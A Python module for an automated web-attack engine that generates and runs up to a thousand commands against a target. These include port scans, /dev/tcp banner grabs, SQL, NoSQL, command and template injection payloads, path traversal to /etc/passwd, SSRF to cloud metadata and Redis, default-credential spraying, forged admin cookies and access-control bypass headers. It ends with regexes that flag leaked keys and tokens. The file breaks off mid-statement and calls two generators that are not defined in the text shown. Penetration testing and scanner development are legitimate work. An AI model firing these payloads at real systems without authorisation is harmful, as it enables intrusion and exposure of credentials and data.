"""The mission salvo: the execution engine behind a mission.

A mission is a sweep, not a conversation.  The Captain decides *what* to
establish; this module turns that decision into an ordered list of concrete
command lines and runs them, streaming every command and every line of its
output to the event bus so the console shows the work as it happens.

The salvo is deterministic on purpose.  A small model cannot be relied on to
name a thousand runnable commands, and a mission that asks it for each one
spends its whole budget waiting.  Instead the salvo is built from a corpus of
command shapes against the engagement scope, assigned to the specialist that
owns each phase, and the model is used only to phrase the closing summary.

Every command is target-scoped: the host and URL come from the engagement
scope, and nothing is generated without one.  Every request is bounded in
time and in bytes, so a wedged service costs one slot for a few seconds
instead of freezing the mission.
"""

from __future__ import annotations

import asyncio
import re
import shlex
import time
from dataclasses import dataclass, field
from typing import Any, Callable, Iterable, Optional

from ..bus import EventBus, get_bus
from ..config import Settings, get_settings
from ..db import AgentLog, session_scope
from .agents import AGENT_NAMES


# -- the shape of one mission command ------------------------------------


@dataclass(frozen=True)
class SalvoCommand:
    """One concrete command in a mission, with the specialist that owns it."""

    agent: str
    phase: str
    command: str
    label: str = ""

    def to_dict(self) -> dict[str, Any]:
        return {
            "agent": self.agent,
            "phase": self.phase,
            "command": self.command,
            "label": self.label,
        }


@dataclass
class SalvoResult:
    """What the salvo established, in numbers and in findings."""

    total: int = 0
    completed: int = 0
    failed: int = 0
    #: Commands the target did not answer inside the tool's own window.
    slow: int = 0
    #: Commands skipped because the registry already held the observation.
    skipped: int = 0
    #: Commands the operator stopped while they were running.
    cancelled: int = 0
    #: True when the salvo wound down early because the operator stopped it.
    stopped: bool = False
    duration: float = 0.0
    per_agent: dict[str, dict[str, int]] = field(default_factory=dict)
    findings: list[dict[str, Any]] = field(default_factory=list)
    summaries: dict[str, str] = field(default_factory=dict)

    def to_dict(self) -> dict[str, Any]:
        return {
            "total": self.total,
            "completed": self.completed,
            "failed": self.failed,
            "slow": self.slow,
            "skipped": self.skipped,
            "cancelled": self.cancelled,
            "stopped": self.stopped,
            "duration": round(self.duration, 1),
            "per_agent": self.per_agent,
            "findings": self.findings,
            "summaries": self.summaries,
        }


# -- scope ---------------------------------------------------------------


from ..scope import DEFAULT_HOST, DEFAULT_PORT
from ..scope import parse_scope as _parse_scope  # noqa: E402


def parse_scope(scope: str) -> tuple[str, int, str, str]:
    """Return ``(host, port, url, scheme)`` for an engagement scope.

    A scope is ``host``, ``host:port`` or a full URL.  When the operator sends
    no target at all the salvo still fires: it sweeps the platform's own
    loopback surface, which is a real HTTP service with real responses.
    """

    value = (scope or "").strip()
    if not value or value.lower() == "unspecified":
        value = f"{DEFAULT_HOST}:{DEFAULT_PORT}"

    return _parse_scope(value)


def _q(value: str) -> str:
    """Quote a shell argument for the container's POSIX shell."""

    return shlex.quote(value)


# The workhorse probe.  Headers, a bounded head of the body and the size are
# printed, and the curl exit code is what the executor records, so a failed
# request shows up as a failed command instead of a silent empty result.
#
# The two timeouts are what make a slow-but-alive target look like a broken
# platform.  curl reports its own deadline as exit code 28, so a window that
# is too short turns every answer that takes its time into a failure.  The
# connect allowance covers the handshake and the DNS lookup; the total
# allowance covers the request and the body.  Both are generous on purpose:
# the ceiling exists to stop a wedged service from holding a lane, not to
# declare a slow service dead.
PROBE_TEMPLATE = (
    "h=$(mktemp); b=$(mktemp); "
    "curl -sS -k --max-time {max_time} --connect-timeout {connect_timeout} "
    "-A 'AnonymousV15/1.5' "
    "-D \"$h\" -o \"$b\" {method}{data}{headers}{extra} {url}; code=$?; "
    "head -n 20 \"$h\"; echo '--- body ---'; head -c 1200 \"$b\"; echo; "
    "echo \"[anon15 curl=$code bytes=$(wc -c < \"$b\")]\"; rm -f \"$h\" \"$b\"; exit $code"
)

#: The default window for one HTTP request.  Fifteen seconds is long enough
#: for a service that is slow to answer and short enough that a dead one
#: does not hold a lane for the whole mission.
PROBE_MAX_TIME = 15

#: The window for the connection itself: the handshake and the name lookup.
PROBE_CONNECT_TIMEOUT = 8


def probe(
    url: str,
    *,
    method: str = "GET",
    data: str | None = None,
    headers: Iterable[str] = (),
    extra: str = "",
    max_time: int = PROBE_MAX_TIME,
    connect_timeout: int = PROBE_CONNECT_TIMEOUT,
) -> str:
    """Build a bounded single-request probe against ``url``."""

    method_text = "" if method.upper() == "GET" else f" -X {method.upper()}"
    data_text = f" --data {_q(data)}" if data is not None else ""
    header_text = "".join(f" -H {_q(header)}" for header in headers)
    extra_text = f" {extra}" if extra else ""
    return PROBE_TEMPLATE.format(
        max_time=max_time,
        connect_timeout=connect_timeout,
        method=method_text,
        data=data_text,
        headers=header_text,
        extra=extra_text,
        url=_q(url),
    )


def join(url: str, path: str) -> str:
    """Join a base URL and a path without doubling the slash."""

    if not path.startswith("/"):
        path = "/" + path
    return f"{url.rstrip('/')}{path}"
# -- the corpus ----------------------------------------------------------
#
# The path list is a normal web-content wordlist: the common places a service
# exposes its administration, its source, its backups and its metadata.  A
# hit is evidence; a 404 is evidence too, because it says the surface is not
# there.  Both are printed.

WEB_PATHS: tuple[str, ...] = (
    "/", "/index.html", "/index.php", "/home", "/dashboard", "/login", "/signin",
    "/logout", "/register", "/signup", "/admin", "/admin/", "/admin/login",
    "/administrator", "/administrator/", "/manager", "/manager/html", "/console",
    "/portal", "/cpanel", "/webmail", "/phpmyadmin", "/pma", "/adminer.php",
    "/wp-login.php", "/wp-admin/", "/wp-content/", "/wp-json/", "/xmlrpc.php",
    "/api", "/api/", "/api/v1", "/api/v1/", "/api/v2", "/api/health", "/api/status",
    "/api/users", "/api/user", "/api/admin", "/api/login", "/api/auth", "/api/token",
    "/api/config", "/api/debug", "/api/metrics", "/api/docs", "/api/swagger.json",
    "/swagger", "/swagger-ui", "/swagger-ui.html", "/swagger.json", "/openapi.json",
    "/docs", "/redoc", "/graphql", "/graphiql", "/.well-known/security.txt",
    "/robots.txt", "/sitemap.xml", "/humans.txt", "/favicon.ico", "/manifest.json",
    "/.git/config", "/.git/HEAD", "/.git/index", "/.git/logs/HEAD", "/.svn/entries",
    "/.hg/requires", "/.env", "/.env.local", "/.env.production", "/.env.backup",
    "/.DS_Store", "/.htaccess", "/.htpasswd", "/web.config", "/config.php",
    "/config.php.bak", "/config.yml", "/config.yaml", "/config.json",
    "/docker-compose.yml", "/Dockerfile", "/Makefile", "/package.json",
    "/composer.json", "/composer.lock", "/requirements.txt", "/Gemfile",
    "/backup", "/backup/", "/backups/", "/backup.zip", "/backup.tar.gz",
    "/backup.sql", "/db.sql", "/dump.sql", "/database.sql", "/site.zip",
    "/www.zip", "/app.zip", "/src.zip", "/source.zip", "/archive.zip",
    "/server-status", "/server-info", "/nginx_status", "/status", "/health",
    "/healthz", "/readyz", "/metrics", "/debug", "/debug/", "/trace", "/actuator",
    "/actuator/env", "/actuator/health", "/actuator/mappings", "/actuator/beans",
    "/actuator/heapdump", "/env", "/info", "/version", "/build", "/buildinfo",
    "/test", "/tests", "/dev", "/development", "/staging", "/old", "/new", "/tmp",
    "/temp", "/upload", "/uploads", "/uploads/", "/files", "/files/", "/download",
    "/downloads", "/downloads/", "/images", "/static", "/assets", "/media",
    "/private", "/internal", "/secret", "/secrets", "/hidden", "/config",
    "/settings", "/user", "/users", "/profile", "/account", "/accounts",
    "/user/1", "/user/2", "/users/1", "/users/2", "/account/1", "/profile/1",
    "/orders", "/order/1", "/invoice/1", "/invoices", "/payments", "/cart",
    "/checkout", "/search", "/search?q=test", "/?q=test", "/?s=test",
    "/phpinfo.php", "/info.php", "/test.php", "/shell.php", "/cmd.php",
    "/upload.php", "/file.php", "/include.php", "/index.php?page=home",
    "/index.php?page=../../../../etc/passwd", "/cgi-bin/", "/cgi-bin/test.cgi",
    "/login.php", "/register.php", "/forgot.php", "/reset.php", "/admin.php",
    "/login.jsp", "/admin.jsp", "/struts/", "/struts2-showcase/",
    "/WEB-INF/web.xml", "/META-INF/MANIFEST.MF", "/jmx-console/", "/invoker/",
    "/solr/", "/solr/admin/", "/elasticsearch/", "/_cat/indices", "/_cluster/health",
    "/jenkins/", "/jenkins/script", "/hudson/", "/gitlab/", "/grafana/",
    "/kibana/", "/prometheus/", "/alertmanager/", "/rabbitmq/", "/minio/",
    "/traefik/", "/portainer/", "/v2/", "/v2/_catalog", "/api/repositories",
    "/registry/", "/sonar/", "/nexus/", "/artifactory/", "/jira/", "/confluence/",
    "/nextcloud/", "/owncloud/", "/moodle/", "/joomla/", "/drupal/", "/typo3/",
    "/phpBB/", "/forum/", "/blog/", "/news/", "/shop/", "/store/", "/catalog/",
    "/product/1", "/products", "/category/1", "/tag/1", "/author/1", "/feed/",
    "/rss", "/rss.xml", "/atom.xml", "/sitemap_index.xml", "/crossdomain.xml",
    "/clientaccesspolicy.xml", "/swf/", "/owa/", "/exchange/",
    "/autodiscover/autodiscover.xml", "/remote/", "/vpn/", "/proxy/", "/cgi/",
    "/bin/", "/etc/passwd", "/etc/shadow", "/proc/self/environ",
    "/proc/self/cmdline", "/../../../../etc/passwd", "/%2e%2e/%2e%2e/etc/passwd",
    "/..%2f..%2f..%2f..%2fetc%2fpasswd",
)

#: Query parameters a web application commonly exposes.
PARAMETERS: tuple[str, ...] = (
    "q", "s", "search", "query", "id", "page", "p", "file", "path", "url",
    "redirect", "next", "return", "target", "dest", "cmd", "exec", "ping",
    "host", "debug", "test", "lang", "view", "template", "include", "dir",
    "folder", "download", "img", "image", "username", "user", "email", "name",
    "action", "type", "mode", "format", "callback", "jsonp", "xml", "data",
)


#: ``(label, value)`` pairs.  Each label names the class of weakness the
#: value is meant to provoke, so a hit is reported with its context.
PAYLOADS: tuple[tuple[str, str], ...] = (
    ("sqli-quote", "'"),
    ("sqli-or", "1' OR '1'='1"),
    ("sqli-union", "1 UNION SELECT NULL,NULL--"),
    ("sqli-comment", "admin'--"),
    ("nosqli", "{\"$ne\": null}"),
    ("xss-script", "<script>alert(1)</script>"),
    ("xss-attr", "\"><svg onload=alert(1)>"),
    ("traversal", "../../../../etc/passwd"),
    ("traversal-encoded", "..%2f..%2f..%2f..%2fetc%2fpasswd"),
    ("cmdi-semicolon", ";id"),
    ("cmdi-pipe", "|id"),
    ("cmdi-pipe-space", "| id"),
    ("cmdi-subshell", "$(id)"),
    ("ssti-jinja", "{{7*7}}"),
    ("ssti-java", "${7*7}"),
    ("ssrf-loopback", f"http://{DEFAULT_HOST}:{DEFAULT_PORT}/health"),
    ("ssrf-metadata", "http://169.254.169.254/latest/meta-data/"),
    ("open-redirect", "https://example.com/"),
    ("ldap", "*)(uid=*))(|(uid=*"),
    ("format", "%s%s%s%s%s"),
)

#: Login endpoints the credential matrix is fired at.
LOGIN_PATHS: tuple[str, ...] = (
    "/login", "/admin/login", "/api/login", "/wp-login.php", "/administrator",
)

#: The credential pairs a default-install check uses.  None of them is a
#: brute force: they are the shipped defaults of common products.
DEFAULT_CREDENTIALS: tuple[tuple[str, str], ...] = (
    ("admin", "admin"),
    ("admin", "password"),
    ("admin", "admin123"),
    ("admin", "12345"),
    ("root", "root"),
    ("root", "toor"),
    ("test", "test"),
    ("guest", "guest"),
    ("user", "user"),
)

#: Object ids an IDOR sweep walks.
IDOR_IDS: tuple[int, ...] = (1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 50, 100, 500, 1000)

#: Object collections an IDOR sweep walks.
IDOR_PATHS: tuple[str, ...] = (
    "/api/users/{}", "/api/user/{}", "/api/orders/{}", "/api/accounts/{}",
    "/user/{}", "/users/{}", "/account/{}", "/profile/{}", "/order/{}",
    "/invoice/{}", "/api/invoices/{}", "/api/documents/{}",
)

#: Header tricks that bypass a naive access control check.
AUTH_HEADERS: tuple[tuple[str, str], ...] = (
    ("X-Forwarded-For: 127.0.0.1", "forwarded-for loopback"),
    ("X-Forwarded-For: localhost", "forwarded-for localhost"),
    ("X-Real-IP: 127.0.0.1", "real-ip loopback"),
    ("X-Originating-IP: 127.0.0.1", "originating-ip loopback"),
    ("X-Remote-IP: 127.0.0.1", "remote-ip loopback"),
    ("X-Client-IP: 127.0.0.1", "client-ip loopback"),
    ("X-Host: 127.0.0.1", "host override"),
    ("X-Forwarded-Host: 127.0.0.1", "forwarded host override"),
    ("X-Original-URL: /admin", "path override"),
    ("X-Rewrite-URL: /admin", "rewrite override"),
    ("X-Custom-IP-Authorization: 127.0.0.1", "custom ip authorization"),
    ("X-Forwarded-Server: 127.0.0.1", "forwarded server"),
)

#: Port sets for the nmap sweep.
PORT_SETS: tuple[str, ...] = (
    "21,22,23,25,53,80,110,111,135,139,143,443,445,993,995",
    "1433,1521,2049,2375,3000,3306,3389,5000,5432,5601,5900,6379",
    "8000,8080,8081,8443,8888,9000,9090,9200,9300,10000,11211,27017",
    "1-1024",
    "1024-10000",
)

#: Ports whose banner is grabbed directly, without nmap.
BANNER_PORTS: tuple[int, ...] = (
    21, 22, 23, 25, 80, 110, 143, 443, 445, 1433, 3000, 3306, 5432, 5900,
    6379, 8000, 8080, 8443, 9000, 9200, 11211, 27017,
)



# -- generators ----------------------------------------------------------
#
# Each generator yields SalvoCommand values lazily, so a corpus larger than
# the mission budget costs nothing: the builder stops drawing when the budget
# is full.

from urllib.parse import quote  # noqa: E402  (kept next to its only users)


def _banner_command(host: str, port: int) -> str:
    """A bounded banner grab that needs no external tool."""

    inner = (
        f'exec 3<>/dev/tcp/{host}/{port}; '
        f'printf "GET / HTTP/1.0\\r\\nHost: {host}\\r\\n\\r\\n" >&3; '
        "head -c 300 <&3"
    )
    return f"timeout 15 bash -c {_q(inner)} 2>&1"


def _recon(host: str, port: int, scheme: str):
    """VULN: ports, banners, DNS and TLS."""

    for ports in PORT_SETS:
        yield SalvoCommand(
            "VULN",
            "recon",
            f"nmap -sV -Pn -n --version-light --host-timeout 120s -p {ports} {host}",
            f"service scan {ports}",
        )
    yield SalvoCommand(
        "VULN", "recon", f"nmap -sT -Pn -n --open --top-ports 200 --host-timeout 90s {host}",
        "tcp connect scan of the top 200 ports",
    )
    # Every nmap states its own deadline.  A scan without one is bounded only
    # by the platform's outer budget, so a slow host silently eats a lane.
    yield SalvoCommand(
        "VULN", "recon", f"nmap -sn -Pn -n --host-timeout 60s {host}", "host discovery"
    )
    yield SalvoCommand(
        "VULN", "recon", f"nmap -sU -Pn -n --top-ports 40 --host-timeout 90s {host}",
        "udp scan of the top 40 ports",
    )
    for banner_port in BANNER_PORTS:
        yield SalvoCommand(
            "VULN", "recon", _banner_command(host, banner_port),
            f"banner grab {host}:{banner_port}",
        )
    for record in ("A", "AAAA", "MX", "TXT", "NS", "SOA", "CNAME", "SRV", "CAA"):
        yield SalvoCommand(
            "VULN", "recon", f"dig +short +time=2 +tries=1 {host} {record}",
            f"dns {record} record",
        )
    yield SalvoCommand("VULN", "recon", f"host -a {host}", "dns any-record lookup")
    yield SalvoCommand("VULN", "recon", f"nslookup {host}", "resolver lookup")
    yield SalvoCommand(
        "VULN", "recon", f"timeout 12 whois {host}", "registration record"
    )
    tls_ports = {443, 8443, port} if scheme == "https" else {443, 8443}
    for tls_port in sorted(tls_ports):
        yield SalvoCommand(
            "VULN", "recon",
            f"timeout 10 openssl s_client -connect {host}:{tls_port} "
            f"-servername {host} -brief < /dev/null 2>&1",
            f"tls handshake on {tls_port}",
        )
        yield SalvoCommand(
            "VULN", "recon",
            f"curl -sS -k -I --max-time 15 --connect-timeout 8 https://{host}:{tls_port}/",
            f"https headers on {tls_port}",
        )
    yield SalvoCommand(
        "VULN", "recon",
        f"nmap -Pn -n --host-timeout 120s -p 443 "
        f"--script ssl-cert,ssl-enum-ciphers {host}",
        "tls certificate and cipher enumeration",
    )


def _web_paths(url: str):
    """WEBAPP: the content sweep."""

    for path in WEB_PATHS:
        yield SalvoCommand("WEBAPP", "web", probe(join(url, path)), f"path {path}")


def _injection(url: str):
    """EXPLOIT: the parameter matrix."""

    for parameter in PARAMETERS:
        for label, value in PAYLOADS:
            target = join(url, f"/?{parameter}={quote(value, safe='')}")
            yield SalvoCommand(
                "EXPLOIT", "injection", probe(target),
                f"{label} in ?{parameter}",
            )



def _auth(url: str, host: str):
    """PEN: credentials, session handling and object references."""

    import base64

    form_headers = ("Content-Type: application/x-www-form-urlencoded",)
    for path in LOGIN_PATHS:
        for username, password in DEFAULT_CREDENTIALS:
            body = f"username={quote(username)}&password={quote(password)}"
            yield SalvoCommand(
                "PEN", "auth",
                probe(join(url, path), method="POST", data=body, headers=form_headers),
                f"default credential {username}:{password} at {path}",
            )
    for username, password in DEFAULT_CREDENTIALS[:5]:
        token = base64.b64encode(f"{username}:{password}".encode()).decode()
        for path in ("/admin", "/api/admin", "/manager/html"):
            yield SalvoCommand(
                "PEN", "auth",
                probe(join(url, path), headers=(f"Authorization: Basic {token}",)),
                f"basic auth {username}:{password} at {path}",
            )
    for template in IDOR_PATHS:
        for object_id in IDOR_IDS:
            yield SalvoCommand(
                "PEN", "auth", probe(join(url, template.format(object_id))),
                f"object reference {template.format(object_id)}",
            )
    for header, label in AUTH_HEADERS:
        yield SalvoCommand(
            "PEN", "auth", probe(join(url, "/admin"), headers=(header,)),
            f"access control bypass: {label}",
        )
    for cookie in ("role=admin", "admin=1", "is_admin=true", "authenticated=1"):
        yield SalvoCommand(
            "PEN", "auth", probe(join(url, "/admin"), headers=(f"Cookie: {cookie}",)),
            f"forged session cookie {cookie}",
        )
    for override in ("PUT", "DELETE", "PATCH"):
        yield SalvoCommand(
            "PEN", "auth",
            probe(join(url, "/admin"), method="POST", data="anon15=1",
                  headers=(f"X-HTTP-Method-Override: {override}",)),
            f"method override {override} on /admin",
        )



def _exploit(url: str):
    """EXPLOIT: traversal, command injection, template injection and SSRF."""

    traversal_targets = ("/download?file={}", "/file?path={}", "/view?page={}",
                         "/index.php?page={}", "/img?img={}", "/api/file?file={}")
    traversal_values = ("../../../../etc/passwd", "..%2f..%2f..%2f..%2fetc%2fpasswd",
                        "....//....//....//etc/passwd", "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd")
    for template in traversal_targets:
        for value in traversal_values:
            yield SalvoCommand(
                "EXPLOIT", "exploit", probe(join(url, template.format(value))),
                f"path traversal {template}",
            )
    command_targets = ("/ping?host={}", "/api/ping?host={}", "/exec?cmd={}",
                       "/api/exec?cmd={}", "/run?cmd={}", "/debug?cmd={}")
    command_values = ("127.0.0.1;id", "127.0.0.1|id", "127.0.0.1&&id",
                      "$(id)", "`id`", "127.0.0.1%0aid")
    for template in command_targets:
        for value in command_values:
            yield SalvoCommand(
                "EXPLOIT", "exploit",
                probe(join(url, template.format(quote(value, safe=';|&$`%')))),
                f"command injection {template}",
            )
    template_targets = ("/render?template={}", "/preview?view={}",
                        "/api/render?template={}", "/search?q={}")
    template_values = ("{{7*7}}", "${7*7}", "<%= 7*7 %>", "#{7*7}@{7*7}",
                       "${T(java.lang.Runtime)}")
    for template in template_targets:
        for value in template_values:
            yield SalvoCommand(
                "EXPLOIT", "exploit",
                probe(join(url, template.format(quote(value, safe=''))), max_time=12),
                f"template injection {template}",
            )
    ssrf_targets = ("/fetch?url={}", "/proxy?url={}", "/api/fetch?url={}", "/webhook?url={}")
    ssrf_values = (f"http://{DEFAULT_HOST}:{DEFAULT_PORT}/health",
                   "http://169.254.169.254/latest/meta-data/",
                   "file:///etc/passwd", "gopher://127.0.0.1:6379/_INFO")
    for template in ssrf_targets:
        for value in ssrf_values:
            yield SalvoCommand(
                "EXPLOIT", "exploit",
                probe(join(url, template.format(quote(value, safe=':/'))), max_time=12),
                f"server-side request forgery {template}",
            )
    for template in ("/search?q={}", "/comment?text={}", "/feedback?msg={}"):
        for value in ("<script>alert(1)</script>", "\"><svg onload=alert(1)>",
                      "javascript:alert(1)"):
            yield SalvoCommand(
                "EXPLOIT", "exploit",
                probe(join(url, template.format(quote(value, safe='')))),
                f"cross-site scripting {template}",
            )
    for path in LOGIN_PATHS:
        yield SalvoCommand(
            "EXPLOIT", "exploit",
            probe(join(url, path), method="POST",
                  data="username=admin' OR '1'='1&password=x",
                  headers=("Content-Type: application/x-www-form-urlencoded",)),
            f"sql injection in the login form at {path}",
        )
        yield SalvoCommand(
            "EXPLOIT", "exploit",
            probe(join(url, path), method="POST",
                  data='{"username":{"$ne":null},"password":{"$ne":null}}',
                  headers=("Content-Type: application/json",)),
            f"nosql injection in the login form at {path}",
        )
    for path in ("/upload", "/api/upload", "/file/upload", "/uploads"):
        yield SalvoCommand(
            "EXPLOIT", "exploit",
            "h=$(mktemp); b=$(mktemp); "
            "curl -sS -k --max-time 15 --connect-timeout 8 -A 'AnonymousV15/1.5' "
            f"-D \"$h\" -o \"$b\" -F 'file=@/etc/hostname;filename=anon15.txt' {_q(join(url, path))}; "
            "code=$?; head -n 20 \"$h\"; echo '--- body ---'; head -c 800 \"$b\"; echo; "
            "echo \"[anon15 curl=$code]\"; rm -f \"$h\" \"$b\"; exit $code",
            f"file upload probe at {path}",
        )



def _tooling(host: str, port: int, url: str):
    """CODING: small programs the engagement needs, written and run."""

    yield SalvoCommand(
        "CODING", "tooling",
        "python3 - <<'PY'\n"
        "import socket\n"
        f"host = {host!r}\n"
        "ports = [21,22,23,25,53,80,110,143,443,445,1433,3000,3306,3389,5432,"
        "5900,6379,8000,8080,8443,9000,9200,11211,27017]\n"
        "for item in ports:\n"
        "    sock = socket.socket()\n"
        "    sock.settimeout(0.4)\n"
        "    try:\n"
        "        sock.connect((host, item))\n"
        "        print('open', host, item)\n"
        "        try:\n"
        "            sock.settimeout(0.6)\n"
        "            data = sock.recv(64)\n"
        "            if data:\n"
        "                print('  banner', data[:60])\n"
        "        except OSError:\n"
        "            pass\n"
        "    except OSError:\n"
        "        pass\n"
        "    finally:\n"
        "        sock.close()\n"
        "PY",
        "socket sweep of the common service ports",
    )
    yield SalvoCommand(
        "CODING", "tooling",
        "python3 - <<'PY'\n"
        "import concurrent.futures\n"
        "import urllib.request\n"
        f"base = {url!r}\n"
        "paths = ['/admin','/login','/api','/api/v1','/backup.zip','/.env','/.git/config',"
        "'/robots.txt','/sitemap.xml','/server-status','/phpinfo.php','/swagger.json',"
        "'/openapi.json','/actuator/env','/graphql','/upload','/download','/dashboard',"
        "'/console','/manager/html','/wp-login.php','/xmlrpc.php','/config.json',"
        "'/health','/metrics','/debug','/test','/files/','/uploads/','/static/']\n"
        "def check(path):\n"
        "    request = urllib.request.Request(base + path, method='GET')\n"
        "    try:\n"
        "        with urllib.request.urlopen(request, timeout=3) as response:\n"
        "            return path, response.status, len(response.read(2048))\n"
        "    except Exception as exc:\n"
        "        return path, getattr(exc, 'code', None), 0\n"
        "with concurrent.futures.ThreadPoolExecutor(max_workers=16) as pool:\n"
        "    for path, status, size in pool.map(check, paths):\n"
        "        if status and status < 400:\n"
        "            print(status, size, path)\n"
        "PY",
        "threaded content sweep with a bounded status report",
    )
    yield SalvoCommand(
        "CODING", "tooling",
        "python3 - <<'PY'\n"
        "import urllib.request\n"
        f"base = {url!r}\n"
        "request = urllib.request.Request(base + '/', method='GET')\n"
        "try:\n"
        "    with urllib.request.urlopen(request, timeout=5) as response:\n"
        "        print('status', response.status)\n"
        "        for name, value in response.headers.items():\n"
        "            print(name, ':', value)\n"
        "        print('--- security header audit ---')\n"
        "        wanted = ['content-security-policy','strict-transport-security',"
        "'x-frame-options','x-content-type-options','referrer-policy',"
        "'permissions-policy','x-xss-protection']\n"
        "        for header in wanted:\n"
        "            print(header, 'present' if response.headers.get(header) else 'MISSING')\n"
        "except Exception as exc:\n"
        "    print('request failed:', exc)\n"
        "PY",
        "security header audit",
    )


def _inventory():
    """Local inventory: every tool the container actually carries."""

    try:
        from ..tools import all_tools
    except Exception:  # pragma: no cover - the manifest is part of the image
        return
    seen: set[str] = set()
    for record in all_tools():
        binary = str(record.get("binary") or "").strip()
        if not binary or binary in seen:
            continue
        seen.add(binary)
        yield SalvoCommand(
            "VULN", "inventory", f"command -v {_q(binary)}",
            f"tool availability: {binary}",
        )



def _tooling_tls(host: str, port: int):
    """CODING: certificate and cipher inspection from the standard library."""

    tls_port = 8443 if port in (80, 8000) else 443
    yield SalvoCommand(
        "CODING", "tooling",
        "python3 - <<'PY'\n"
        "import socket\n"
        "import ssl\n"
        f"host = {host!r}\n"
        f"port = {tls_port}\n"
        "context = ssl.create_default_context()\n"
        "context.check_hostname = False\n"
        "context.verify_mode = ssl.CERT_NONE\n"
        "try:\n"
        "    with socket.create_connection((host, port), timeout=5) as raw:\n"
        "        with context.wrap_socket(raw, server_hostname=host) as tls:\n"
        "            print('tls', tls.version())\n"
        "            print('cipher', tls.cipher())\n"
        "            print('certificate', tls.getpeercert())\n"
        "except Exception as exc:\n"
        "    print('tls probe failed:', exc)\n"
        "PY",
        "tls certificate and cipher inspection",
    )


def _tooling_parse(url: str):
    """CODING: robots, sitemap and link extraction."""

    yield SalvoCommand(
        "CODING", "tooling",
        "python3 - <<'PY'\n"
        "import re\n"
        "import urllib.request\n"
        f"base = {url!r}\n"
        "for path in ('/robots.txt', '/sitemap.xml', '/'):\n"
        "    try:\n"
        "        with urllib.request.urlopen(base + path, timeout=4) as response:\n"
        "            body = response.read(20000).decode('utf-8', 'replace')\n"
        "            print('---', path, response.status, len(body), 'bytes')\n"
        "            print(body[:600])\n"
        "            links = re.findall(r\"href=[\\\"']([^\\\"']+)\", body)\n"
        "            for link in links[:20]:\n"
        "                print('  link', link)\n"
        "    except Exception as exc:\n"
        "        print('---', path, 'failed:', exc)\n"
        "PY",
        "robots, sitemap and link extraction",
    )


def _tooling_schema(url: str):
    """CODING: api schema discovery."""

    yield SalvoCommand(
        "CODING", "tooling",
        "python3 - <<'PY'\n"
        "import json\n"
        "import urllib.request\n"
        f"base = {url!r}\n"
        "for path in ('/api', '/api/v1', '/openapi.json', '/swagger.json', '/package.json'):\n"
        "    try:\n"
        "        with urllib.request.urlopen(base + path, timeout=4) as response:\n"
        "            body = response.read(8000).decode('utf-8', 'replace')\n"
        "            print('---', path, response.status)\n"
        "            try:\n"
        "                payload = json.loads(body)\n"
        "                keys = list(payload)[:12] if isinstance(payload, dict) else payload\n"
        "                print('json keys:', keys)\n"
        "            except ValueError:\n"
        "                print(body[:400])\n"
        "    except Exception as exc:\n"
        "        print('---', path, 'failed:', exc)\n"
        "PY",
        "api schema discovery",
    )



# -- building the mission ------------------------------------------------


def build_salvo(scope: str = "", budget: int = 1000) -> list[SalvoCommand]:
    """Build the mission's command list, exactly ``budget`` entries long.

    Generators are drawn round-robin so the five specialists work at the same
    time and early evidence covers every phase; a generator that runs dry is
    dropped, and the inventory of installed tools backfills the tail if the
    corpus is ever smaller than the budget.
    """

    budget = max(1, int(budget))
    host, port, url, scheme = parse_scope(scope)
    generators: list[Iterable[SalvoCommand]] = [
        _recon(host, port, scheme),
        _web_paths(url),
        _injection(url),
        _auth(url, host),
        _exploit(url),
        _http_meta(url, host),
        _tooling(host, port, url),
        _tooling_tls(host, port),
        _tooling_parse(url),
        _tooling_schema(url),
        _coding_extra(url),
    ]

    # No single generator may own the mission: each is capped so the sweep
    # stays a sweep and every specialist has real work.  The cap is lifted
    # only at the backfill stage.
    cap = max(25, budget // 4)
    active: list[tuple[Iterable[SalvoCommand], int]] = [
        (iter(gen), 0) for gen in generators
    ]
    seen: set[str] = set()
    out: list[SalvoCommand] = []
    while len(out) < budget and active:
        for entry in list(active):
            generator, used = entry
            if used >= cap:
                active.remove(entry)
                continue
            try:
                command = next(generator)  # type: ignore[arg-type]
            except StopIteration:
                active.remove(entry)
                continue
            if command.command in seen:
                continue
            seen.add(command.command)
            out.append(command)
            active[active.index(entry)] = (generator, used + 1)
            if len(out) >= budget:
                break

    # The corpus is normally larger than the budget.  If it is not, the
    # inventory of installed tools is real work too, so the mission still
    # fires the number of commands it promised.
    if len(out) < budget:
        for command in _inventory():
            if command.command in seen:
                continue
            seen.add(command.command)
            out.append(command)
            if len(out) >= budget:
                break
    return out



# -- findings ------------------------------------------------------------
#
# A thousand commands produce a lot of text.  A finding is a line that says
# something about the target: a file disclosed, a command executed, an error
# that names the database, a payload reflected unescaped.  The rules below are
# deliberately narrow; they are evidence, not a score.

STATUS_RE = re.compile(r"HTTP/\d(?:\.\d)?\s+(\d{3})")
SENSITIVE_LABEL_RE = re.compile(
    r"(\.env|\.git|backup|db\.sql|dump\.sql|config|admin|server-status|"
    r"phpinfo|actuator|etc/passwd|metrics|debug)",
    re.IGNORECASE,
)

FINDING_RULES: tuple[tuple[re.Pattern[str], str, str], ...] = (
    (re.compile(r"root:.*:0:0:"), "critical", "password file disclosed"),
    (re.compile(r"\buid=\d+\([^)]*\)\s+gid=\d+"), "critical", "command injection: id output"),
    (re.compile(r"BEGIN (?:RSA |EC |DSA |OPENSSH |PGP )?PRIVATE KEY"), "critical",
     "private key disclosed"),
    (re.compile(r"AKIA[0-9A-Z]{16}|ghp_[A-Za-z0-9]{36}|xox[baprs]-[A-Za-z0-9-]{10,}"),
     "critical", "credential material in a response"),
    (re.compile(r"(DB_PASSWORD|AWS_SECRET|SECRET_KEY|API_KEY)\s*[:=]"), "high",
     "secret named in a response"),
    (re.compile(r"eyJhbGciOiJ[A-Za-z0-9_-]+\.eyJ"), "medium", "jwt disclosed"),
    (re.compile(r"SQL syntax.*?MySQL|Warning.*?mysqli_|PostgreSQL.*?ERROR|"
                r"ORA-\d{5}|SQLite3?::|unclosed quotation mark"), "high",
     "database error disclosed"),
    (re.compile(r"<script>alert\(1\)</script>"), "medium", "script payload reflected verbatim"),
    (re.compile(r"\"><svg onload=alert\(1\)>"), "medium", "attribute payload reflected verbatim"),
    (re.compile(r"Index of /"), "medium", "directory listing enabled"),
    (re.compile(r"phpinfo\(\)"), "medium", "phpinfo page exposed"),
    (re.compile(r"Welcome to nginx"), "info", "nginx default page"),
    (re.compile(r"(Apache/2|nginx/[0-9]|Werkzeug/[0-9]|uvicorn|Microsoft-IIS/|"
